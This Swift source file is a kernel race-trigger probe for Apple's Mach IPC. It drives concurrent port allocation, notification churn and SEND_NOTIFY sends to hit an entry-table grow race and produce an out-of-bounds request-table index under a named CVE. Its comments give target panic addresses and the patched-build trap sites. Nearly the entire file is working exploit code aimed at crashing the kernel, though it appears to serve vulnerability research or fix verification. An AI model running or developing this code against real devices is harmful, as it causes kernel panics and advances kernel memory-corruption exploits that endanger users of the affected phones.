import Darwin
import Foundation

/// K-IPC1 — entry-table grow race aimed at the `ipc_port` request-table OOB
/// index (CVE-2026-112507, 27.0.1 Site-2 free path `ipc_port_request_cancel`).
///
/// 27.2 added consumer-side bounds checks to
/// `ipc_port_request_{cancel,type,sparm,alloc}`; all four consume
/// `entry->ie_request`. This probe tries to *produce* an out-of-range
/// `ie_request` through the last unguarded producer candidate: the unlocked
/// `ipc_entry_grow_table` rescan, which snapshots `obase[i].ie_request` and
/// copies it (and `ie_bits`) into the live table. It drives that window with
/// four concurrent mutator classes:
///
///   * grow  — `mach_port_allocate_name` at climbing indices, forcing
///             `ipc_entry_grow_table` (the rescan under test),
///   * notif — register/cancel DEAD_NAME / NO_SENDERS / SEND_POSSIBLE
///             requests on live ports (request-table slot churn + grow),
///   * sparm — fill+arm SEND_POSSIBLE ports and send with `MACH_SEND_NOTIFY`,
///             the send path that captures and later replays `dest_request`
///             into `ipc_port_request_sparm` (Site 3),
///   * churn — rapid allocate/destroy so the entry freelist moves across the
///             rescan window without a co-operating lock.
///
/// Bounded and non-destructive. The oracle is a kernel panic, NOT a userspace
/// return code:
///   A / 24A446 (16e iPhone17,5, target): panic PC inside one of the verified
///       sites — Site-1 type 0xfffffff00ab86c64, Site-2 cancel
///       0xfffffff00ab86cd0, Site-3 sparm 0xfffffff00ab86b2c, Site-4/5 alloc
///       0xfffffff00ab863dc / 0xfffffff00ab864ac (receipt:
///       results/ipc_port_request_table_16e_AB_sites_2026-12-09.md).
///   B / 24B156 (16e, 27.2): fail-safe `brk #0xbffc` at the new bound traps
///       (Site-1 0xfffffff00abcace0, Site-2 0xfffffff00abcada0, Site-3
///       0xfffffff00abcab54).
///   The OLD A15 pair's PCs (0xa214xxx / desc 0xc7bdxx) do NOT apply to the
///   16e; the symlinked A15 kernelcache is a different device.
/// A surviving process with normal kern_return codes means the producer was
/// NOT hit this run.
enum IpcRace1 {
    private static let NOTIFY_FIRST: mach_msg_id_t = 0o100
    private static let NOTIFY_SEND_POSSIBLE = NOTIFY_FIRST + 0o002
    private static let NOTIFY_NO_SENDERS    = NOTIFY_FIRST + 0o006
    private static let NOTIFY_DEAD_NAME     = NOTIFY_FIRST + 0o010

    private static let MAKE_SEND: mach_msg_type_name_t = 20
    private static let MAKE_SEND_ONCE: mach_msg_type_name_t = 21
    private static let SEND_NOTIFY: Int32 = 0x80

    private final class Ctx {
        let lock = NSLock()
        var stop = false
        // Live receive-right ports used as grow / notify targets. Capped.
        var pool: [mach_port_t] = []
        // Send-once notification sink names handed to the kernel. Capped.
        var notifies: [mach_port_t] = []
        var krHist: [Int32: Int] = [:]
        var allocOK = 0
        var allocFail = 0
        var namedOK = 0
        var namedFail = 0
        var tableSize = 0
        var perNameFail: [Int32: Int] = [:]
        var notifyOK = 0
        var notifyCancel = 0
        var sparmArms = 0
        var sparmKR: [Int32: Int] = [:]
        var nextNameIndex: UInt32 = 64
        // K-IPC1 pinned churn: request-bearing entries created and destroyed so
        // that an entry carrying a live `ie_request` cycles through the grow
        // rescan range. `reg` = DEAD_NAME requests registered; `kill` = ports
        // destroyed (entry freed with the request slot still at +0xc).
        var pinnedReg = 0
        var pinnedKill = 0

        func tally(_ kr: kern_return_t) {
            lock.lock(); krHist[kr, default: 0] += 1; lock.unlock()
        }
        func stopped() -> Bool {
            lock.lock(); defer { lock.unlock() }; return stop
        }
        /// Allocate a receive port and push it into the pool, evicting the
        /// oldest beyond `cap`. Returns the port (0 on failure).
        func addLive(cap: Int) -> mach_port_t {
            var p: mach_port_t = 0
            if mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &p) != KERN_SUCCESS {
                lock.lock(); allocFail += 1; lock.unlock()
                return 0
            }
            lock.lock()
            allocOK += 1
            pool.append(p)
            let evict = pool.count > cap ? pool.removeFirst() : 0
            lock.unlock()
            if evict != 0 { mach_port_destroy(mach_task_self_, evict) }
            return p
        }
        /// Take a random live port without removing it.
        func pick() -> mach_port_t {
            lock.lock(); defer { lock.unlock() }
            guard !pool.isEmpty else { return 0 }
            return pool[Int.random(in: 0..<pool.count)]
        }
        /// Take (remove) up to `n` live ports for destruction.
        func take(_ n: Int) -> [mach_port_t] {
            lock.lock(); defer { lock.unlock() }
            let k = min(n, pool.count)
            if k == 0 { return [] }
            let removed = Array(pool.prefix(k))
            pool.removeFirst(k)
            return removed
        }
        /// Track a send-once sink name, evicting the oldest beyond `cap`.
        func keepNotify(_ name: mach_port_t, cap: Int) {
            if name == 0 { return }
            lock.lock()
            notifies.append(name)
            let evict = notifies.count > cap ? notifies.removeFirst() : 0
            lock.unlock()
            if evict != 0 { mach_port_destroy(mach_task_self_, evict) }
        }
        func claimNameIndex() -> UInt32 {
            lock.lock(); defer { lock.unlock() }
            let i = nextNameIndex
            // 16-bit index space; stop climbing once we reach the top.
            if nextNameIndex < 0xffff - 4 { nextNameIndex += 1 }
            return i
        }
        func noteNamed(_ kr: kern_return_t) {
            lock.lock()
            if kr == KERN_SUCCESS { namedOK += 1; } else {
                namedFail += 1
                perNameFail[kr, default: 0] += 1
            }
            lock.unlock()
        }
    }

    static func run(seconds: Int = 30, threads: Int = 4) -> [String] {
        var lines: [String] = [
            "ipc1race — K-IPC1 entry-table grow race → request-table OOB index",
            "  target A/24A446 oracle: panic PC in 0xfffffff00a214000-0xfffffff00a216000",
            "  fixed  B/24B119 oracle: brk @ desc 0xc7bddc/0xc7bdc8/0xc7bdb4/0xc7bda0",
            "  a surviving process with normal kr means the producer was NOT hit",
        ]
        let secs = max(2, min(seconds, 300))
        let nthreads = max(2, min(threads, 8))
        let deadline = Date().addingTimeInterval(Double(secs))
        let ctx = Ctx()

        // Seed a baseline live set so the notify/evict workers have targets.
        for _ in 0..<64 { _ = ctx.addLive(cap: 4096) }
        lines.append("  seeded live pool=\(ctx.pool.count)")

        // Measure actual IPC entry table headroom so the grow burst is sized
        // to reliably reach KERN_NO_SPACE and trigger ipc_entry_grow_table.
        // Add 128 as margin for the pool + any concurrent allocs.
        var spaceInfo = ipc_info_space_basic_t()
        let spKR = mach_port_space_basic_info(mach_task_self_, &spaceInfo)
        let batchSize: Int
        if spKR == KERN_SUCCESS && spaceInfo.iisb_table_size > spaceInfo.iisb_table_inuse {
            let headroom = Int(spaceInfo.iisb_table_size - spaceInfo.iisb_table_inuse)
            batchSize = headroom + 128
            lines.append("  table_size=\(spaceInfo.iisb_table_size) in_use=\(spaceInfo.iisb_table_inuse) headroom=\(headroom) → start burst=\(batchSize) (ratcheted per round)")
        } else {
            // Fallback if the syscall fails or table is already at capacity.
            batchSize = 8192
            lines.append("  portcount kr=\(spKR) — using fallback burst=\(batchSize)")
        }

        let group = DispatchGroup()

        // ---- worker 1: ratchet the entry table so every round crosses capacity
        // and therefore runs ipc_entry_grow_table (the rescan under test) -----
        // mach_port_allocate_name is restricted on iOS 27 (uid=501), and
        // `ipc_entry_alloc` grows the table automatically, so KERN_NO_SPACE is
        // never observed on the anonymous path. The earlier fill-then-destroy
        // design also shot itself in the foot: destroying the whole batch
        // rebuilt a freelist of exactly that size, so after the first grow the
        // burst fit again and the rescan ran once per process.
        //
        // The table never shrinks (ipc_entry_dealloc only pushes onto the free
        // list), so repeated windows require *raising the high-water mark*:
        // allocate the current headroom plus margin (which forces one grow),
        // then release only part of the batch both to leave the notify/sparm
        // workers free entries and to keep the next round above capacity.
        // Growth is roughly 1/8 per step, so a 1024-entry table yields on the
        // order of 40 rescan windows before the 131072/305834-entry cap.
        group.enter()
        DispatchQueue.global(qos: .userInitiated).async {
            defer { group.leave() }
            var lastSize = Int(spaceInfo.iisb_table_size)
            while !ctx.stopped() {
                var info = ipc_info_space_basic_t()
                guard mach_port_space_basic_info(mach_task_self_, &info) == KERN_SUCCESS else { break }
                let size = Int(info.iisb_table_size)
                let inuse = Int(info.iisb_table_inuse)
                ctx.lock.lock(); ctx.tableSize = size; ctx.lock.unlock()
                if size > lastSize {
                    lastSize = size
                    ctx.lock.lock(); ctx.namedOK += 1; ctx.lock.unlock()
                }
                // Allocate the headroom plus margin: this crosses capacity and
                // so invokes ipc_entry_grow_table. The kernel's accounting can
                // briefly report in_use > table_size while another worker is
                // changing the space; never let that snapshot create a bogus
                // or overflowing Swift range.
                let available = size >= inuse ? (size - inuse) : 1
                // The table can be larger than the old 4096-port cap after a
                // prior run.  Keep the burst bounded, but do not silently
                // stop below capacity: that turns a long campaign into a
                // pure alloc/destroy stress with zero grow windows.
                //
                // `portcount` reports `burst_needed = headroom + 128`; on a
                // grown table that is > 32768 (e.g. table_size=34133,
                // headroom=33969 -> 34097), so the old `min(..., 32768)`
                // ceiling clamped the burst *below* `available` and no round
                // crossed capacity — the §288 "burst capped 32768 < headroom"
                // zero-grow result.  But the burst must stay under the
                // per-process port limit: an uncapped `available + 32` lets the
                // burst climb with the ratcheted table until `mach_port_allocate`
                // trips EXC_RESOURCE/PORT_SPACE ("Exceeded per-process Port
                // Limit 131072") and the kernel kills the helper (observed
                // 2026-11-11, faulting worker-1 allocate loop).  Size to the
                // real headroom, capped at 65536: enough to cross a 34133-/
                // 34097-headroom table, safely below 131072.
                let burst = min(max(available, 1) + 32, 65536)
                var batch: [mach_port_t] = []
                batch.reserveCapacity(burst)
                for _ in 0..<burst {
                    var p: mach_port_t = 0
                    if mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &p) == KERN_SUCCESS {
                        batch.append(p)
                    } else {
                        break
                    }
                }
                if batch.isEmpty { break }   // table at max / no memory: no more windows
                // The table high-water mark does not shrink when entries are
                // destroyed, so retaining half of every batch is unnecessary
                // and eventually kills the harness at the per-process
                // 131072-port limit before the race can run for its budget.
                // Free the whole batch after the grow; the enlarged table and
                // freelist remain in the kernel for the next rescan window.
                for p in batch {
                    mach_port_destroy(mach_task_self_, p)
                }
                ctx.lock.lock(); ctx.namedFail += 1; ctx.lock.unlock()
            }
        }

        // ---- worker 2: notification register/cancel churn ---------------------
        group.enter()
        DispatchQueue.global(qos: .userInitiated).async {
            defer { group.leave() }
            var round = 0
            while !ctx.stopped() {
                let p = ctx.pick()
                if p == 0 { usleep(500); continue }
                var n: mach_port_t = 0
                guard mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &n) == KERN_SUCCESS else {
                    usleep(300); continue
                }
                var prev: mach_port_t = 0
                let msgid: mach_msg_id_t
                switch round % 3 {
                case 0: msgid = NOTIFY_DEAD_NAME
                case 1: msgid = NOTIFY_SEND_POSSIBLE
                default: msgid = NOTIFY_NO_SENDERS
                }
                let kr = mach_port_request_notification(
                    mach_task_self_, p, msgid, 0, n, MAKE_SEND_ONCE, &prev)
                ctx.tally(kr)
                if kr == KERN_SUCCESS {
                    ctx.lock.lock(); ctx.notifyOK += 1; ctx.lock.unlock()
                    if prev != 0 { mach_port_destroy(mach_task_self_, prev) }
                    // Immediately cancel: `ipc_right_dnrequest` -> cancel ->
                    // alloc atomic swap; the request-table slot is freed and
                    // reallocated across the rescan window.
                    var prev2: mach_port_t = 0
                    let kr2 = mach_port_request_notification(
                        mach_task_self_, p, msgid, 0, mach_port_t(0), MAKE_SEND_ONCE, &prev2)
                    if kr2 == KERN_SUCCESS {
                        ctx.lock.lock(); ctx.notifyCancel += 1; ctx.lock.unlock()
                    }
                    // prev2 is the old SEND_ONCE right returned by the cancel call;
                    // must be deallocated or the port space leaks one name per loop.
                    if prev2 != 0 { mach_port_deallocate(mach_task_self_, prev2) }
                    // The request was cancelled above, so the sink receive right
                    // has no remaining purpose. Keeping it alive (or merely
                    // capping an array of sinks) still grows the process port
                    // namespace fast enough to terminate the harness before the
                    // grow/rescan race can run its budget.
                    mach_port_destroy(mach_task_self_, n)
                } else {
                    mach_port_destroy(mach_task_self_, n)
                }
                round += 1
            }
        }

        // ---- worker 3: SEND_POSSIBLE arm + MACH_SEND_NOTIFY send (Site 3) -----
        group.enter()
        DispatchQueue.global(qos: .userInitiated).async {
            defer { group.leave() }
            while !ctx.stopped() {
                var dest: mach_port_t = 0
                var sink: mach_port_t = 0
                if mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &dest) != KERN_SUCCESS {
                    usleep(300); continue
                }
                // Make the queue tiny so `ip_full(dest)` is true and the
                // send-possible request is armed rather than coalesced.
                var lim = mach_port_limits_t(mpl_qlimit: 1)
                _ = withUnsafeMutablePointer(to: &lim) { lp -> kern_return_t in
                    mach_port_set_attributes(mach_task_self_, dest, MACH_PORT_LIMITS_INFO,
                                             mach_port_info_t(OpaquePointer(lp)), 1)
                }
                var prev: mach_port_t = 0
                if mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &sink) == KERN_SUCCESS {
                    let kr = mach_port_request_notification(
                        mach_task_self_, dest, NOTIFY_SEND_POSSIBLE, 0, sink, MAKE_SEND_ONCE, &prev)
                    ctx.tally(kr)
                    if kr == KERN_SUCCESS {
                        // dest is a RECEIVE right (we allocated it). Insert a SEND right
                        // under the same name so we can use COPY_SEND for both sends.
                        _ = mach_port_insert_right(mach_task_self_, dest, dest,
                                                   mach_msg_type_name_t(MACH_MSG_TYPE_MAKE_SEND))
                        // fill: one queued message makes the qlimit-1 queue full.
                        _ = sendHeader(to: dest, notify: false)
                        // arm: the SEND_NOTIFY send captures dest_request = ie_request
                        // and later fires ipc_port_request_sparm (Site 3).
                        let kr2 = sendHeader(to: dest, notify: true)
                        ctx.lock.lock(); ctx.sparmArms += 1; ctx.sparmKR[kr2, default: 0] += 1; ctx.lock.unlock()
                    }
                }
                if prev != 0 { mach_port_destroy(mach_task_self_, prev) }
                mach_port_destroy(mach_task_self_, dest)
                if sink != 0 { mach_port_destroy(mach_task_self_, sink) }
            }
        }

        // ---- worker 4..n: entry-table alloc/destroy churn ---------------------
        // Swift traps when constructing a Range whose lower bound exceeds its
        // upper bound. The public command permits two worker threads, which
        // intentionally runs only the grow and SEND_NOTIFY workers, so do not
        // form `3..<nthreads` unless at least one extra worker exists.
        if nthreads > 3 {
            for w in 3..<nthreads {
                group.enter()
                DispatchQueue.global(qos: .userInitiated).async {
                    defer { group.leave() }
                    if w % 2 == 1 {
                        // destroy/rebuild pool entries (freelist movement)
                        while !ctx.stopped() {
                            let victims = ctx.take(8)
                            for v in victims { mach_port_destroy(mach_task_self_, v) }
                            for _ in 0..<8 { _ = ctx.addLive(cap: 4096) }
                        }
                    } else {
                        // tight allocate/destroy (name churn)
                        while !ctx.stopped() {
                            var p: mach_port_t = 0
                            if mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &p) == KERN_SUCCESS {
                                ctx.lock.lock(); ctx.allocOK += 1; ctx.lock.unlock()
                                mach_port_destroy(mach_task_self_, p)
                            } else {
                                ctx.lock.lock(); ctx.allocFail += 1; ctx.lock.unlock()
                                usleep(200)
                            }
                        }
                    }
                }
            }
        }

        // ---- worker 2b: request-bearing entry churn (K-IPC1 pinned) ----------
        // The grow-rescan tear needs an OLD-range entry that currently carries a
        // nonzero `ie_request` to be freed and reallocated while a rescan pass
        // snapshots it. So: allocate a name, give it a SEND right, register a
        // DEAD_NAME request (sets entry->ie_request), then destroy the port —
        // the entry deallocates (+0xc becomes ie_next) and the very next
        // allocate reuses the same low index. That cycles a REQUEST-BEARING
        // entry through the exact [low_mod,hi_mod] range the rescan copies,
        // which the pool-based notify worker (worker 2) does not do: worker 2
        // registers/cancels on long-lived pool ports and never frees the entry
        // that carries the request.
        group.enter()
        DispatchQueue.global(qos: .userInitiated).async {
            defer { group.leave() }
            while !ctx.stopped() {
                var p: mach_port_t = 0
                guard mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &p) == KERN_SUCCESS else {
                    usleep(150); continue
                }
                // Give the name a SEND right so a dead-name request can attach.
                _ = mach_port_insert_right(mach_task_self_, p, p, MAKE_SEND)
                var sink: mach_port_t = 0
                guard mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &sink) == KERN_SUCCESS else {
                    mach_port_destroy(mach_task_self_, p)
                    continue
                }
                var prev: mach_port_t = 0
                let kr = mach_port_request_notification(
                    mach_task_self_, p, NOTIFY_DEAD_NAME, 0, sink, MAKE_SEND_ONCE, &prev)
                if kr == KERN_SUCCESS {
                    ctx.lock.lock(); ctx.pinnedReg += 1; ctx.lock.unlock()
                }
                // Kill the port: the entry returns to the freelist while the
                // request slot value is still present at +0xc for a snapshot
                // read that races one load behind.
                mach_port_destroy(mach_task_self_, p)
                ctx.lock.lock(); ctx.pinnedKill += 1; ctx.lock.unlock()
                if prev != 0 { mach_port_destroy(mach_task_self_, prev) }
                if sink != 0 { mach_port_destroy(mach_task_self_, sink) }
            }
        }

        let wait = group.wait(timeout: .now() + .seconds(secs + 3))
        ctx.lock.lock(); ctx.stop = true; ctx.lock.unlock()
        _ = group.wait(timeout: .now() + 3)

        ctx.lock.lock()
        let pool = ctx.pool; ctx.pool.removeAll()
        let notifies = ctx.notifies; ctx.notifies.removeAll()
        ctx.lock.unlock()
        for p in pool { mach_port_destroy(mach_task_self_, p) }
        for n in notifies { mach_port_destroy(mach_task_self_, n) }

        lines.append(wait == .timedOut ? "  run: TIMEOUT (\(secs)s cap, workers stopped)" : "  run: joined (\(secs)s cap)")
        lines.append("  entry-table grows completed=\(ctx.namedOK) rounds=\(ctx.namedFail) final_size=\(ctx.tableSize)")
        lines.append("  alloc: ok=\(ctx.allocOK) fail=\(ctx.allocFail)")
        lines.append("  notify: register_ok=\(ctx.notifyOK) cancel_ok=\(ctx.notifyCancel)")
        lines.append("  pinned: reg=\(ctx.pinnedReg) kill=\(ctx.pinnedKill) (request-bearing entry churn)")
        lines.append("  sparm: arm_rounds=\(ctx.sparmArms) \(fmt(ctx.sparmKR))")
        lines.append("  kern_return histogram (\(ctx.krHist.values.reduce(0, +)) notify calls):")
        for (kr, n) in ctx.krHist.sorted(by: { $0.key < $1.key }) {
            lines.append(String(format: "    kr=%#x count=%d", UInt32(bitPattern: kr), n))
        }
        lines.append("  survived=yes  (no kernel abort observed this run)")
        lines.append("  note: a hit is a panic/brk, not a userspace kr. After reboot run")
        lines.append("        `portcount` for the IPC table state and capture the panic log")
        lines.append("        from the device console (the in-process state is gone).")
        return lines
    }

    /// Minimal send. `notify=true` sets MACH_SEND_NOTIFY so the send path
    /// captures `dest_request` and re-arms via `ipc_port_request_sparm`.
    /// `makeRight=true` uses MAKE_SEND (caller has a RECEIVE right for dest,
    /// not a SEND right); false uses COPY_SEND (caller has a SEND right).
    private static func sendHeader(to dest: mach_port_t,
                                   notify: Bool,
                                   makeRight: Bool = false) -> kern_return_t {
        var msg = mach_msg_header_t()
        let disp: UInt32 = makeRight ? UInt32(MACH_MSG_TYPE_MAKE_SEND)
                                     : UInt32(MACH_MSG_TYPE_COPY_SEND)
        msg.msgh_bits = disp
        msg.msgh_size = UInt32(MemoryLayout<mach_msg_header_t>.size)
        msg.msgh_remote_port = dest
        msg.msgh_local_port = 0
        msg.msgh_voucher_port = 0
        msg.msgh_id = 0
        var opts = MACH_SEND_MSG
        if notify { opts |= SEND_NOTIFY }
        // For SEND_NOTIFY (Site 3): use a 1ms timeout so the kernel parks the
        // message (allowing ipc_port_request_sparm to capture ie_request) rather
        // than returning MACH_SEND_TIMED_OUT immediately with timeout=0.
        // For plain sends (fill): timeout=0 is fine.
        let timeout: mach_msg_timeout_t = notify ? 1 : 0
        opts |= MACH_SEND_TIMEOUT
        return withUnsafeMutablePointer(to: &msg) { p -> kern_return_t in
            mach_msg(p, opts, p.pointee.msgh_size, 0,
                     mach_port_name_t(MACH_PORT_NULL), timeout, mach_port_name_t(MACH_PORT_NULL))
        }
    }

    private static func fmt(_ hist: [Int32: Int]) -> String {
        let parts = hist.sorted(by: { $0.key < $1.key }).map {
            String(format: "%#x:%d", UInt32(bitPattern: $0.key), $0.value)
        }
        return parts.isEmpty ? "{}" : "{" + parts.joined(separator: ",") + "}"
    }
}
